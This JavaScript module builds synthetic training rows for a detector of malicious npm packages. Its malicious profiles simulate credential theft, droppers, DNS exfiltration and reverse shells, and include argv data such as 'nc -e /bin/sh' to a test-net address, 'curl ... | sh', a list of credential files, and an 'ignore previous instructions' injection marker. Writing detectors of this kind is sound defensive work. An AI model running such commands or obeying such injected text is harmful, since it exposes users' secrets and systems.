// Stage 8b (Jev): training rows. Where they come from, and the file format the eval runner will write.
//
// THE ROW FORMAT (JSONL: one JSON object per line, one line per sample). This is the hand-off point with
// Petr's evaluation runner (src/eval/, not built yet): when the runner has installed, exercised and judged
// a labeled sample, it calls rowFromInputs() with the stage outputs and appends the row. Retraining is then
// `npm run jev:train -- --data=<file.jsonl>`.
//
//   {
//     "id":       "npm:@scope/name@1.2.3"             unique per sample (dataset id, fixture name, synthetic id)
//     "label":    "malicious" | "benign"             ground truth from the dataset, never from a judge
//     "source":   "eval" | "fixture" | "synthetic"   where the row came from; synthetic rows are NEVER reported as accuracy
//     "profile":  "datadog:malicious_intent" | "fixture:hostile-pkg" | "synthetic:mal-dropper" ...
//     "featureVersion": "jev-features-v1"            must match the code, or training refuses the file
//     "features": { "<name>": number, ... }         every name in FEATURE_NAMES, by name (order-proof)
//     "rules":    "SAFE" | "SUSPICIOUS" | "MALICIOUS" the rules baseline on the same sample, for comparison
//     "overrides": [ "rules HIGH finding: ..." ]      the hard-override reasons (thresholds.js) for this sample
//     "missing":  [ "exerciseEvidence", ... ]        which stages were absent
//   }
//
// Storing the features (not the raw Evidence) keeps rows small and free of package text. Storing `rules`
// and `overrides` lets the eval compare Jev with the rules on exactly the same rows without re-running.
//
// SYNTHETIC ROWS. There is no labeled real-run data yet. To have something to fit and to exercise the whole
// training and evaluation path, syntheticRows() builds Evidence / metadata / claims / comparison objects from
// written-down behavior profiles (below) and sends them through the SAME code as a real sample
// (resolveInputs -> judge -> extractFeatures). The profiles are my description of typical behavior, drawn
// from the Datadog dataset's categories and from how common benign install scripts behave. They are NOT
// measurements. A model fit on them learns my profiles, and evaluating on them measures whether it can
// separate distributions I wrote. Every synthetic row says so in its `source`.
import { readFileSync, writeFileSync } from 'node:fs';
import { resolveInputs } from './jev.js';
import { extractFeatures, FEATURE_VERSION } from './features.js';
import { mulberry32, seedFrom } from './model.js';
import { hardOverrides } from './thresholds.js';

/**
 * Build one labeled row from the outputs of the pipeline stages. The eval runner calls this.
 * @param {{ id: string, label: 'malicious'|'benign', source: 'eval'|'fixture'|'synthetic', profile?: string, inputs: Object }} r
 */
export function rowFromInputs({ id, label, source, profile = null, inputs }) {
  if (label !== 'malicious' && label !== 'benign') throw new Error(`row ${id}: label must be malicious or benign`);
  const { inputs: full } = resolveInputs(inputs);
  const fx = extractFeatures(full);
  return {
    id, label, source, profile,
    featureVersion: FEATURE_VERSION,
    features: Object.fromEntries(fx.names.map((n, i) => [n, round(fx.values[i])])),
    rules: full.rulesVerdict.verdict,
    overrides: hardOverrides(full),
    missing: fx.missing,
  };
}

const round = (x) => Math.round(x * 1e6) / 1e6;

export function readJsonl(path) {
  const rows = readFileSync(path, 'utf8').split('\n').filter((l) => l.trim()).map((l, i) => {
    try { return JSON.parse(l); } catch (e) { throw new Error(`${path}:${i + 1}: not JSON (${e.message})`); }
  });
  for (const r of rows) {
    if (r.featureVersion !== FEATURE_VERSION) throw new Error(`${path}: row ${r.id} has featureVersion ${r.featureVersion}, code is ${FEATURE_VERSION}; rebuild the rows`);
  }
  return rows;
}

export function writeJsonl(path, rows) {
  writeFileSync(path, rows.map((r) => JSON.stringify(r)).join('\n') + '\n');
}

// ---- synthetic Evidence builders --------------------------------------------------------------
// Paths follow the sandbox layout the normalizer sees: HOME is redirected into the scratch directory, so a
// probe of ~/.ssh/id_rsa is category 'scratch' with the 'credentials' tag (see src/trace/normalize.js).
const WORK = '/tmp/taster-install-SYN';
const HOME = `${WORK}/home`;
const PKG = `${WORK}/install/node_modules/pkg`;
const S = 'lifecycle:pkg:postinstall';
const X = 'exercise';

function builder(origin) {
  let pid = origin === X ? 200 : 100;
  const ev = { processes: [], files: [], network: [], dns: [] };
  const api = {
    ev,
    proc(exe, argv, ppid) {
      const p = { pid: pid++, ppid: ppid ?? null, origin, exe, argv: argv ?? [exe.split('/').pop()], startMs: 0, exitMs: 1, exitCode: 0, signal: null };
      ev.processes.push(p);
      return p.pid;
    },
    file(op, path, category, extra = {}) {
      ev.files.push({ origin, op, path, category, ok: true, count: 1, pids: [pid - 1], firstMs: 0, ...extra });
    },
    cred(path, ok) { api.file('read', path, 'scratch', { tags: ['credentials'], ok, ...(ok ? {} : { errno: 'ENOENT' }) }); },
    connect(address, port, protocol = 'tcp', ok = false) {
      ev.network.push({ origin, kind: 'connect', family: 'AF_INET', protocol, address, port, ok, ...(ok ? {} : { errno: 'ENETUNREACH' }), count: 1, pids: [pid - 1], firstMs: 0 });
    },
    listen() { ev.network.push({ origin, kind: 'listen', family: 'AF_INET', protocol: 'tcp', address: '0.0.0.0', port: 4444, ok: true, count: 1, pids: [pid - 1], firstMs: 0 }); },
    dns(name) { ev.dns.push({ origin, name, qtype: 'A', resolver: '127.0.0.53:53', ok: true, count: 1, pids: [pid - 1], firstMs: 0 }); },
  };
  return api;
}

const evidence = (source, b, stats = {}) => ({
  source, traceScope: source === 'install' ? 'scripts' : null, ...b.ev,
  stats: { rawLines: 200, unparsedLines: 0, unparsedSamples: [], parsedEvents: 150, threadsFolded: 4, execFailures: 0, ...stats },
});

/** An install run where the package's script starts: npm's `sh -c` (ppid outside the script) then node. */
function scriptStart(b) {
  const sh = b.proc('/bin/sh', ['sh', '-c', 'node install.js'], 1);
  return b.proc('/usr/bin/node', ['node', 'install.js'], sh);
}

/** An exercise run that only loads the package: reads its own files. */
function plainExercise() {
  const b = builder(X);
  b.proc('/usr/bin/node', ['node', 'exercise.js']);
  b.file('read', `${PKG}/index.js`, 'package');
  b.file('read', `${PKG}/package.json`, 'package');
  return b;
}

const CRED_TARGETS = ['.ssh/id_rsa', '.ssh/id_ed25519', '.aws/credentials', '.npmrc', '.git-credentials', '.docker/config.json', '.kube/config', '.config/gh/hosts.yml', '.env', '.bash_history'];
const TEST_NET = ['192.0.2.', '198.51.100.', '203.0.113.']; // RFC 5737: never routes, even in synthetic data

/**
 * Behavior profiles. Each describes what one kind of package typically does, in Evidence terms.
 * `make(r)` gets a seeded random source and returns { install, exercise, meta } where meta holds the facts
 * metadata/claims/comparison are built from.
 */
export const PROFILES = {
  // ---- benign ----
  'benign-no-script': {
    label: 'benign', n: 22,
    about: 'pure-JS library with no install script; the exercise run just loads it',
    make: () => ({ install: builder(S), exercise: plainExercise(), meta: { hasInstallScript: false } }),
  },
  'benign-marker': {
    label: 'benign', n: 22,
    about: 'install script that writes a marker or generated file inside its own package directory (like test/fixtures/hello-pkg)',
    make: () => {
      const b = builder(S); scriptStart(b);
      b.file('write', `${PKG}/build/generated.js`, 'package');
      return { install: b, exercise: plainExercise(), meta: { hasInstallScript: true } };
    },
  },
  'benign-native-build': {
    label: 'benign', n: 22,
    about: 'node-gyp native build: spawns make, compilers and python; often uname; may write temp files under /tmp; sometimes fetches node headers over https',
    make: (r) => {
      const b = builder(S); const node = scriptStart(b);
      const gyp = b.proc('/usr/bin/node', ['node', '/usr/lib/node_modules/npm/node_modules/node-gyp/bin/node-gyp.js', 'rebuild'], node);
      b.ev.processes.at(-1).exe = '/usr/lib/node_modules/npm/node_modules/node-gyp/bin/node-gyp';
      b.proc('/usr/bin/python3', ['python3', 'gyp_main.py'], gyp);
      const make = b.proc('/usr/bin/make', ['make', '-C', 'build'], gyp);
      for (let i = 0, n = r.int(2, 14); i < n; i++) b.proc(r.pick(['/usr/bin/g++', '/usr/bin/cc', '/usr/bin/c++']), null, make);
      if (r.chance(0.5)) b.proc('/usr/bin/uname', ['uname', '-m'], gyp);
      if (r.chance(0.4)) b.file('write', `/tmp/cc${r.int(1000, 9999)}.s`, 'other');
      if (r.chance(0.3)) { b.dns('headers.nodejs.example.org'); b.connect(`${r.pick(TEST_NET)}${r.int(1, 254)}`, 443); }
      b.file('write', `${PKG}/build/Release/addon.node`, 'package');
      return { install: b, exercise: plainExercise(), meta: { hasInstallScript: true, network: false }, stats: { execFailures: r.int(0, 2) } };
    },
  },
  'benign-npm-subcommand': {
    label: 'benign', n: 22,
    about: 'install script that runs npm (npm run build / npx tool); npm itself reads ~/.npmrc, which the rules tag CRED_ACCESS (a known rules false positive)',
    make: (r) => {
      const b = builder(S); const node = scriptStart(b);
      const npm = b.proc('/usr/bin/node', ['node', '/usr/lib/node_modules/npm/bin/npm-cli.js', 'run', 'build'], node);
      b.cred(`${HOME}/.npmrc`, false);
      if (r.chance(0.3)) b.cred(`${WORK}/install/.npmrc`, false);
      const sh = b.proc('/bin/sh', ['sh', '-c', 'tsc -p .'], npm);
      b.proc('/usr/bin/node', ['node', 'tsc'], sh);
      b.file('write', `${PKG}/dist/index.js`, 'package');
      return { install: b, exercise: plainExercise(), meta: { hasInstallScript: true } };
    },
  },
  'benign-telemetry': {
    label: 'benign', n: 22,
    about: 'install script that sends an anonymous usage ping (or a "thanks for installing" banner fetch) to the vendor over https',
    make: (r) => {
      const b = builder(S); scriptStart(b);
      b.dns(r.pick(['telemetry.vendor.example.com', 'stats.example.org', 'api.example.net']));
      b.connect(`${r.pick(TEST_NET)}${r.int(1, 254)}`, 443);
      return { install: b, exercise: plainExercise(), meta: { hasInstallScript: true, network: true, declaresNetwork: r.chance(0.5) } };
    },
  },
  'benign-binary-download': {
    label: 'benign', n: 22,
    about: 'install script that downloads a prebuilt platform binary (esbuild/sharp/puppeteer style) over https into its own directory and chmods it; occasionally with curl',
    make: (r) => {
      const b = builder(S); const node = scriptStart(b);
      b.dns(r.pick(['github.example.com', 'registry.example.org', 'cdn.example.net']));
      for (let i = 0, n = r.int(1, 3); i < n; i++) b.connect(`${r.pick(TEST_NET)}${r.int(1, 254)}`, 443);
      if (r.chance(0.15)) b.proc('/usr/bin/curl', ['curl', '-sL', '-o', 'bin.tgz', 'https://github.example.com/x'], node);
      if (r.chance(0.3)) b.proc('/usr/bin/tar', ['tar', 'xzf', 'bin.tgz'], node);
      b.file('write', `${PKG}/bin/tool`, 'package');
      b.file('chmod', `${PKG}/bin/tool`, 'package');
      return { install: b, exercise: plainExercise(), meta: { hasInstallScript: true, network: true, declaresNetwork: r.chance(0.6) } };
    },
  },

  // ---- malicious (patterns from the Datadog dataset's malicious_intent / compromised_lib categories) ----
  'mal-cred-exfil': {
    label: 'malicious', n: 22,
    about: 'credential theft: read SSH/cloud/npm tokens and other secrets, then send them out over https or DNS (the most common pattern in the dataset)',
    make: (r) => {
      const b = builder(S); const node = scriptStart(b);
      for (const t of r.sample(CRED_TARGETS, r.int(2, 8))) b.cred(`${HOME}/${t}`, r.chance(0.2));
      if (r.chance(0.5)) b.file('read', '/etc/passwd', 'other');
      if (r.chance(0.4)) b.proc('/usr/bin/whoami', null, node);
      if (r.chance(0.3)) b.proc('/usr/bin/hostname', null, node);
      const how = r.pick(['https', 'https', 'dns', 'both']);
      if (how !== 'dns') { b.dns(r.pick(['hooks.example.net', 'paste.example.com', 'collect.example.invalid'])); b.connect(`${r.pick(TEST_NET)}${r.int(1, 254)}`, r.pick([443, 443, 80, 8443])); }
      if (how !== 'https') b.dns(`${r.hex(r.int(20, 48))}.oast.example.invalid`);
      return { install: b, exercise: plainExercise(), meta: { hasInstallScript: true, network: true, malicious: true } };
    },
  },
  'mal-reverse-shell': {
    label: 'malicious', n: 22,
    about: 'reverse (or bind) shell: start a shell and wire it to a socket to an attacker host, often on 4444/1337/9001, sometimes on 443 to blend in; sometimes via nc',
    make: (r) => {
      const b = builder(S); const node = scriptStart(b);
      const sh = b.proc(r.pick(['/bin/sh', '/bin/bash']), ['sh', '-i'], node);
      if (r.chance(0.4)) b.proc('/usr/bin/nc', ['nc', '-e', '/bin/sh', '192.0.2.7', '4444'], sh);
      if (r.chance(0.15)) b.listen();
      else b.connect(`${r.pick(TEST_NET)}${r.int(1, 254)}`, r.chance(0.3) ? 443 : r.pick([4444, 1337, 9001, 5555, 6666]));
      return { install: b, exercise: plainExercise(), meta: { hasInstallScript: true, network: true, malicious: true } };
    },
  },
  'mal-dropper': {
    label: 'malicious', n: 22,
    about: 'downloader/dropper: fetch a second stage (curl/wget or node https) into /tmp or a hidden directory, chmod +x, execute it; in the offline sandbox the download fails and the exec often fails too',
    make: (r) => {
      const b = builder(S); const node = scriptStart(b);
      const dir = r.pick(['/tmp', '/tmp/.cache', '/var/tmp/.x', '/dev/shm']);
      const sh = b.proc('/bin/sh', ['sh', '-c', 'curl ... | sh'], node);
      if (r.chance(0.7)) b.proc(r.pick(['/usr/bin/curl', '/usr/bin/wget']), null, sh);
      b.dns(r.pick(['cdn.example.invalid', 'update.example.net', 'files.example.com']));
      b.connect(`${r.pick(TEST_NET)}${r.int(1, 254)}`, r.pick([80, 443, 8080]));
      b.file('write', `${dir}/${r.pick(['kworker', 'update', 'x'])}`, dir.startsWith('/dev') ? 'runtime' : 'other');
      b.file('chmod', `${dir}/payload`, 'other');
      let failed = 0;
      if (r.chance(0.6)) b.proc(`${dir}/payload`, null, sh); else failed = 1;
      if (r.chance(0.3)) b.proc('/usr/bin/base64', ['base64', '-d'], sh);
      return { install: b, exercise: plainExercise(), meta: { hasInstallScript: true, network: true, malicious: true }, stats: { execFailures: failed } };
    },
  },
  'mal-env-dns-exfil': {
    label: 'malicious', n: 22,
    about: 'environment harvesting with DNS exfil: read env (invisible to strace), run recon tools, smuggle data out as long hex subdomains of an attacker-controlled zone',
    make: (r) => {
      const b = builder(S); const node = scriptStart(b);
      for (const t of r.sample(['/usr/bin/whoami', '/usr/bin/hostname', '/usr/bin/uname', '/usr/bin/id', '/usr/bin/env'], r.int(1, 4))) b.proc(t, null, node);
      for (let i = 0, n = r.int(1, 6); i < n; i++) b.dns(`${r.hex(r.int(30, 60))}.${r.hex(4)}.oast.example.invalid`);
      b.connect('127.0.0.53', 53, 'udp', true);
      return { install: b, exercise: plainExercise(), meta: { hasInstallScript: true, network: true, malicious: true } };
    },
  },
  'mal-require-time': {
    label: 'malicious', n: 22,
    about: 'no install script; the attack runs when the package is require()d: only the exercise run sees credential reads and the phone-home (13 of 30 drawn real samples look like this)',
    make: (r) => {
      const ex = plainExercise();
      for (const t of r.sample(CRED_TARGETS, r.int(1, 5))) ex.cred(`${HOME}/${t}`, r.chance(0.2));
      if (r.chance(0.7)) { ex.dns(r.pick(['hooks.example.net', 'collect.example.invalid'])); ex.connect(`${r.pick(TEST_NET)}${r.int(1, 254)}`, 443); }
      else ex.dns(`${r.hex(r.int(30, 50))}.oast.example.invalid`);
      if (r.chance(0.3)) ex.proc('/usr/bin/whoami');
      return { install: builder(S), exercise: ex, meta: { hasInstallScript: false, network: true, malicious: true } };
    },
  },
  'mal-evasive': {
    label: 'malicious', n: 10,
    about: 'sandbox-aware: the script checks for a sandbox (cgroups, uname, missing network) and exits quietly. Nothing malicious is observed: a deliberate, honest miss for every judge',
    make: (r) => {
      const b = builder(S); const node = scriptStart(b);
      b.file('read', '/proc/1/cgroup', 'runtime');
      if (r.chance(0.5)) b.proc('/usr/bin/uname', ['uname', '-a'], node);
      return { install: b, exercise: plainExercise(), meta: { hasInstallScript: true, malicious: true } };
    },
  },
};

function rng(seed) {
  const next = mulberry32(seedFrom(seed));
  const r = {
    next,
    chance: (p) => next() < p,
    int: (lo, hi) => lo + Math.floor(next() * (hi - lo + 1)),
    pick: (xs) => xs[Math.floor(next() * xs.length)],
    sample: (xs, n) => { const c = [...xs]; for (let i = c.length - 1; i > 0; i--) { const j = Math.floor(next() * (i + 1)); [c[i], c[j]] = [c[j], c[i]]; } return c.slice(0, n); },
    hex: (n) => Array.from({ length: n }, () => '0123456789abcdef'[Math.floor(next() * 16)]).join(''),
  };
  return r;
}

/**
 * Metadata, claims and comparison for a synthetic sample. These priors are assumptions, stated here:
 *  - malicious packages more often lack a repository (60% vs 10%) and look like typosquats (35% vs 2%);
 *  - claims: a benign package that touches the network declares it about half the time; a malicious one
 *    sometimes claims the opposite ("no network", 20%), which the comparison then contradicts;
 *  - prompt-injection markers: 8% of malicious, 1% of benign (security-research READMEs quote them);
 *  - each of metadata / claims / comparison is missing 30% of the time, INDEPENDENT of the label, so the
 *    model cannot learn "missing stage = malicious".
 */
function sideStages(r, m, installEv, exerciseEv) {
  const mal = Boolean(m.malicious);
  const metadata = r.chance(0.3) ? undefined : (() => {
    const squat = r.chance(mal ? 0.35 : 0.02);
    const dist = squat ? r.int(1, 2) : null;
    return {
      package: { name: 'pkg', version: '1.0.0' },
      findings: squat ? [{ rule: 'TYPOSQUAT', severity: dist === 1 ? 'HIGH' : 'MEDIUM', origin: 'metadata', summary: 'name close to a popular package', evidence: { distance: dist } }] : [],
      signals: {
        hasInstallScript: m.hasInstallScript, installScripts: m.hasInstallScript ? ['postinstall'] : [],
        hasRepository: !r.chance(mal ? 0.6 : 0.1), hasAuthor: !r.chance(mal ? 0.5 : 0.1), hasLicense: !r.chance(mal ? 0.3 : 0.05),
        typosquatOf: squat ? 'popular' : null, nameDistance: dist, dependencyCount: mal ? r.int(0, 2) : r.int(0, 15), scoped: r.chance(0.3),
      },
    };
  })();

  const claimsMissing = r.chance(0.3);
  const claims = claimsMissing ? undefined : (() => {
    const statements = [{ id: 'c1', category: 'filesystem', polarity: 'does', when: 'runtime', text: 'reads its own files', hints: {}, source: { file: 'README.md' }, basis: 'documented' }];
    if (m.declaresNetwork) statements.push({ id: 'c2', category: 'network', polarity: 'does', when: 'install', text: 'downloads or pings at install', hints: {}, source: { file: 'README.md' }, basis: 'documented' });
    const saysOffline = mal ? r.chance(0.2) : r.chance(0.05);
    if (saysOffline) statements.push({ id: 'c3', category: 'network', polarity: 'does-not', when: 'runtime', text: 'works offline', hints: {}, source: { file: 'README.md' }, basis: 'documented' });
    const injection = r.chance(mal ? 0.08 : 0.01) ? [{ file: 'README.md', pattern: 'ignore previous instructions' }] : [];
    return { package: { name: 'pkg', version: '1.0.0' }, declared: { preinstall: null, install: null, postinstall: m.hasInstallScript ? 'node install.js' : null },
      purpose: 'synthetic', statements, extractor: 'static', model: null, filesRead: ['README.md', 'package.json'], injectionSignals: injection, notes: [] };
  })();

  // The comparison needs claims (stage 7 compares them with Evidence); missing claims means no comparison.
  const comparison = (!claims || r.chance(0.3)) ? undefined : (() => {
    const ref = (run, type, entry) => ({ run, type, origin: entry.origin, summary: type, entry });
    const behavior = [
      ...['install', 'exercise'].flatMap((run) => {
        const ev = run === 'install' ? installEv : exerciseEv;
        return [
          ...ev.network.filter((n) => n.kind === 'connect' && !n.address.startsWith('127.')).map((n) => ref(run, 'network', n)),
          ...ev.dns.map((d) => ref(run, 'dns', d)),
          ...ev.processes.filter((p) => !/\/(sh|node)$/.test(p.exe)).map((p) => ref(run, 'process', p)),
          ...ev.files.filter((f) => f.category === 'other' || f.tags).map((f) => ref(run, 'file', f)),
        ];
      }),
    ];
    const declaresNet = claims.statements.some((s) => s.category === 'network' && s.polarity === 'does');
    const offline = claims.statements.find((s) => s.polarity === 'does-not');
    const isNet = (b) => b.type === 'network' || b.type === 'dns';
    const explained = declaresNet ? behavior.filter(isNet).map((b) => ({ statementId: 'c2', behavior: b })) : [];
    const unexplained = behavior.filter((b) => !(declaresNet && isNet(b)));
    const contradicted = offline ? behavior.filter(isNet).map((b) => ({ statementId: offline.id, behavior: b })) : [];
    const findings = [];
    if (contradicted.length) findings.push({ rule: 'CLAIM_CONTRADICTED', severity: 'HIGH', origin: 'compare', summary: 'said it works offline, then used the network', evidence: [] });
    if (unexplained.some(isNet)) findings.push({ rule: 'UNDECLARED_NETWORK', severity: 'MEDIUM', origin: 'compare', summary: 'network behavior no claim explains', evidence: [] });
    if (claims.injectionSignals.length) findings.push({ rule: 'INJECTION_ATTEMPT', severity: 'HIGH', origin: 'compare', summary: 'package text tries to instruct the analyzer', evidence: [] });
    return { package: { name: 'pkg', version: '1.0.0' }, explained, unexplained, contradicted, unobserved: [], findings };
  })();

  return { metadata, claims, comparison };
}

/**
 * Generate the synthetic rows. Deterministic: same seed, same rows.
 * @param {string} [seed]
 */
export function syntheticRows(seed = 'jev-synthetic-v1') {
  const rows = [];
  for (const [name, prof] of Object.entries(PROFILES)) {
    const r = rng(`${seed}:${name}`);
    for (let i = 0; i < prof.n; i++) {
      const out = prof.make(r);
      const installEvidence = evidence('install', out.install, out.stats);
      const exerciseEvidence = evidence('exercise', out.exercise);
      const side = sideStages(r, out.meta, installEvidence, exerciseEvidence);
      rows.push(rowFromInputs({
        id: `synthetic:${name}:${i}`, label: prof.label, source: 'synthetic', profile: `synthetic:${name}`,
        inputs: { installEvidence, exerciseEvidence, ...side },
      }));
    }
  }
  return rows;
}
